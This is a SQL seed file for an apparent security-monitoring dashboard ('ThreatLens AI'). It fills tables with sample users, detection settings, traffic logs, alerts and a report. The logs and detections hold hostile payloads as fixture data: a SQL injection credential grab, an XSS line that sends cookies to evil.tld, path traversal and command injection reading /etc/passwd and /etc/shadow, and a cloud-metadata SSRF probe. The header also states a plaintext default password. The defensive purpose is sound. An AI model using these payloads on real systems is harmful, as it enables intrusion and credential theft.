-- ============================================================================
-- ThreatLens AI - Seed Data (Initial SOC Analyst & Enterprise Telemetry)
-- Default credential initialized via SEED_DEFAULT_PASSWORD (ThreatLens@2026)
-- ============================================================================

USE threatlens_ai;

-- Sentinel hash is automatically upgraded to a real bcrypt hash on server boot or npm run seed
INSERT IGNORE INTO Users (id, full_name, email, password_hash, role, organization, avatar_color, is_active, last_login_at)
VALUES
  (1, 'Elena Vance', 'admin@threatlens.ai', '$2a$10$SEED_INITIALIZE_ON_BOOT', 'ADMIN', 'ThreatLens Global SOC', '#06b6d4', 1, NOW()),
  (2, 'Marcus Chen', 'analyst@threatlens.ai', '$2a$10$SEED_INITIALIZE_ON_BOOT', 'SOC_ANALYST', 'ThreatLens Global SOC', '#8b5cf6', 1, NOW());

INSERT IGNORE INTO SystemSettings (setting_key, setting_value, updated_by)
VALUES
  ('detection_thresholds', JSON_OBJECT(
    'bruteForceMaxAttempts', 5,
    'bruteForceWindowSeconds', 60,
    'excessiveRequestsPerMinute', 60,
    'highRiskScoreThreshold', 70,
    'criticalRiskScoreThreshold', 85,
    'autoBlockHighRisk', true,
    'enableRealtimeStream', true
  ), 1),
  ('alert_notifications', JSON_OBJECT(
    'emailAlertsEnabled', true,
    'recipientEmail', 'soc-alerts@threatlens.ai',
    'slackWebhookEnabled', false,
    'slackWebhookUrl', '',
    'notifyOnSeverity', JSON_ARRAY('HIGH', 'CRITICAL'),
    'notifyOnBruteForce', true,
    'notifyOnExcessiveRequests', true,
    'digestIntervalMinutes', 30
  ), 1),
  ('blocked_ips', JSON_ARRAY('185.220.101.45', '45.155.205.91', '193.142.146.38'), 1);

-- Seed TrafficLogs (Mix of legitimate traffic and realistic attack telemetry)
INSERT IGNORE INTO TrafficLogs (id, request_id, source_ip, geo_country, user_agent, request_method, url_accessed, query_params, response_status, response_time_ms, bytes_sent, is_suspicious, risk_score, request_timestamp)
VALUES
  (1, '11111111-1111-4111-8111-111111111101', '104.28.14.72', 'US', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36', 'GET', '/api/v1/products', 'category=cloud&page=1', 200, 34, 4820, 0, 4, DATE_SUB(NOW(3), INTERVAL 55 MINUTE)),
  (2, '11111111-1111-4111-8111-111111111102', '185.220.101.45', 'RU', 'sqlmap/1.8.4#stable (https://sqlmap.org)', 'GET', '/api/v1/users/profile', 'id=1%20UNION%20SELECT%20username,password%20FROM%20users--', 403, 12, 512, 1, 96, DATE_SUB(NOW(3), INTERVAL 48 MINUTE)),
  (3, '11111111-1111-4111-8111-111111111103', '45.155.205.91', 'NL', 'Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/125.0', 'POST', '/api/v1/comments', 'q=<script>fetch("https://evil.tld/?c="+document.cookie)</script>', 403, 19, 480, 1, 88, DATE_SUB(NOW(3), INTERVAL 41 MINUTE)),
  (4, '11111111-1111-4111-8111-111111111104', '193.142.146.38', 'DE', 'python-requests/2.32.3', 'POST', '/api/v1/auth/login', 'attempt=7', 401, 28, 320, 1, 82, DATE_SUB(NOW(3), INTERVAL 35 MINUTE)),
  (5, '11111111-1111-4111-8111-111111111105', '91.132.147.210', 'FR', 'curl/8.7.1', 'GET', '/api/v1/files/download', 'file=../../../../etc/passwd', 403, 11, 290, 1, 91, DATE_SUB(NOW(3), INTERVAL 29 MINUTE)),
  (6, '11111111-1111-4111-8111-111111111106', '172.67.182.19', 'US', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) Safari/605.1.15', 'GET', '/dashboard/overview', '', 200, 42, 12400, 0, 5, DATE_SUB(NOW(3), INTERVAL 22 MINUTE)),
  (7, '11111111-1111-4111-8111-111111111107', '103.145.13.88', 'SG', 'Go-http-client/2.0', 'POST', '/api/v1/system/ping', 'host=8.8.8.8;cat%20/etc/shadow', 403, 15, 410, 1, 95, DATE_SUB(NOW(3), INTERVAL 17 MINUTE)),
  (8, '11111111-1111-4111-8111-111111111108', '198.51.100.44', 'GB', 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)', 'GET', '/api/v1/search', 'debug=true&cmd=whoami&redirect=http://169.254.169.254/latest/meta-data/', 403, 14, 395, 1, 79, DATE_SUB(NOW(3), INTERVAL 11 MINUTE)),
  (9, '11111111-1111-4111-8111-111111111109', '154.21.88.12', 'BR', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/126.0.0.0', 'GET', '/api/v1/orders', 'status=paid&limit=20', 200, 51, 8920, 0, 6, DATE_SUB(NOW(3), INTERVAL 6 MINUTE)),
  (10, '11111111-1111-4111-8111-111111111110', '45.95.147.200', 'UA', 'Scrapy/2.11.2 (+https://scrapy.org)', 'GET', '/api/v1/catalog/export', 'page=184', 429, 8, 256, 1, 74, DATE_SUB(NOW(3), INTERVAL 2 MINUTE));

INSERT IGNORE INTO ThreatDetections (id, traffic_log_id, source_ip, threat_type, severity, risk_score, confidence, matched_rule, matched_payload, mitre_tactic, mitigation_action, detected_at)
VALUES
  (1, 2, '185.220.101.45', 'SQL_INJECTION', 'CRITICAL', 96, 98.50, 'SQLI_UNION_SELECT_SIGNATURE', 'id=1 UNION SELECT username,password FROM users--', 'Initial Access / Exploit Public-Facing Application', 'BLOCKED', DATE_SUB(NOW(3), INTERVAL 48 MINUTE)),
  (2, 3, '45.155.205.91', 'XSS', 'HIGH', 88, 95.00, 'XSS_SCRIPT_TAG_EXFIL', '<script>fetch("https://evil.tld/?c="+document.cookie)</script>', 'Execution / Client-Side Script Injection', 'BLOCKED', DATE_SUB(NOW(3), INTERVAL 41 MINUTE)),
  (3, 4, '193.142.146.38', 'BRUTE_FORCE', 'HIGH', 82, 92.00, 'AUTH_BRUTE_FORCE_THRESHOLD', 'POST /api/v1/auth/login (7 failed attempts in 60s)', 'Credential Access / Brute Force', 'RATE_LIMITED', DATE_SUB(NOW(3), INTERVAL 35 MINUTE)),
  (4, 5, '91.132.147.210', 'DIRECTORY_TRAVERSAL', 'CRITICAL', 91, 97.20, 'LFI_DOT_DOT_SLASH_PASSWD', 'file=../../../../etc/passwd', 'Discovery / File and Directory Discovery', 'BLOCKED', DATE_SUB(NOW(3), INTERVAL 29 MINUTE)),
  (5, 7, '103.145.13.88', 'COMMAND_INJECTION', 'CRITICAL', 95, 99.10, 'RCE_SHELL_SEPARATOR_CHAIN', 'host=8.8.8.8;cat /etc/shadow', 'Execution / Command and Scripting Interpreter', 'BLOCKED', DATE_SUB(NOW(3), INTERVAL 17 MINUTE)),
  (6, 8, '198.51.100.44', 'SUSPICIOUS_QUERY_PARAMS', 'HIGH', 79, 89.50, 'SSRF_METADATA_AND_DEBUG_PARAM', 'debug=true&cmd=whoami&redirect=http://169.254.169.254/latest/meta-data/', 'Reconnaissance / Gather Victim Host Information', 'FLAGGED', DATE_SUB(NOW(3), INTERVAL 11 MINUTE)),
  (7, 10, '45.95.147.200', 'EXCESSIVE_REQUESTS', 'MEDIUM', 74, 91.00, 'VOLUMETRIC_RATE_SPIKE_60RPM', '142 requests/min from Scrapy/2.11.2', 'Impact / Endpoint Denial of Service', 'RATE_LIMITED', DATE_SUB(NOW(3), INTERVAL 2 MINUTE));

INSERT IGNORE INTO Alerts (id, alert_code, threat_detection_id, title, description, threat_type, severity, status, source_ip, target_endpoint, risk_score, assigned_to, created_at)
VALUES
  (1, 'ALT-2026-0001', 1, 'Critical SQL Injection Attempt on /api/v1/users/profile', 'Automated sqlmap probe attempted UNION SELECT credential extraction from Users table.', 'SQL_INJECTION', 'CRITICAL', 'OPEN', '185.220.101.45', '/api/v1/users/profile', 96, 1, DATE_SUB(NOW(), INTERVAL 48 MINUTE)),
  (2, 'ALT-2026-0002', 2, 'Stored XSS Cookie Exfiltration Payload Blocked', 'Injected script tag attempting document.cookie exfiltration to external domain.', 'XSS', 'HIGH', 'INVESTIGATING', '45.155.205.91', '/api/v1/comments', 88, 2, DATE_SUB(NOW(), INTERVAL 41 MINUTE)),
  (3, 'ALT-2026-0003', 3, 'Credential Stuffing / Brute Force Spike on Auth Endpoint', 'Multiple rapid HTTP 401 responses detected from automated Python client.', 'BRUTE_FORCE', 'HIGH', 'OPEN', '193.142.146.38', '/api/v1/auth/login', 82, 2, DATE_SUB(NOW(), INTERVAL 35 MINUTE)),
  (4, 'ALT-2026-0004', 4, 'Path Traversal Targeting /etc/passwd', 'Directory traversal payload detected in file download parameter.', 'DIRECTORY_TRAVERSAL', 'CRITICAL', 'RESOLVED', '91.132.147.210', '/api/v1/files/download', 91, 1, DATE_SUB(NOW(), INTERVAL 29 MINUTE)),
  (5, 'ALT-2026-0005', 5, 'OS Command Injection Blocked on Diagnostic Endpoint', 'Shell command chaining (;cat /etc/shadow) intercepted before execution.', 'COMMAND_INJECTION', 'CRITICAL', 'OPEN', '103.145.13.88', '/api/v1/system/ping', 95, 1, DATE_SUB(NOW(), INTERVAL 17 MINUTE)),
  (6, 'ALT-2026-0006', 6, 'Cloud Metadata SSRF & Debug Parameter Probe', 'Nuclei scanner probed AWS IMDSv1 metadata endpoint via redirect parameter.', 'SUSPICIOUS_QUERY_PARAMS', 'HIGH', 'INVESTIGATING', '198.51.100.44', '/api/v1/search', 79, 2, DATE_SUB(NOW(), INTERVAL 11 MINUTE)),
  (7, 'ALT-2026-0007', 7, 'Automated Scraper Exceeding Rate Threshold', 'Scrapy crawler exceeded 60 requests/min rate threshold on catalog export.', 'EXCESSIVE_REQUESTS', 'MEDIUM', 'OPEN', '45.95.147.200', '/api/v1/catalog/export', 74, NULL, DATE_SUB(NOW(), INTERVAL 2 MINUTE));

INSERT IGNORE INTO Reports (id, report_code, title, report_type, period_start, period_end, total_requests, suspicious_count, critical_alerts, avg_risk_score, summary, findings_json, generated_by, format)
VALUES
  (1, 'RPT-2026-001', '24-Hour Enterprise Perimeter Threat Assessment', 'EXECUTIVE_SUMMARY', DATE_SUB(NOW(), INTERVAL 24 HOUR), NOW(), 14820, 412, 18, 64.50,
   'Automated threat intelligence summary covering web application edge traffic, injection probes, and credential abuse patterns.',
   JSON_OBJECT(
     'topThreat', 'SQL_INJECTION',
     'blockedIpsCount', 14,
     'mitigationRate', '97.8%',
     'recommendations', JSON_ARRAY(
       'Enforce strict WAF parameterized validation on /api/v1/users/profile',
       'Apply adaptive CAPTCHA after 3 failed logins on /api/v1/auth/login',
       'Block cloud metadata IP ranges in outbound egress rules'
     )
   ), 1, 'JSON');
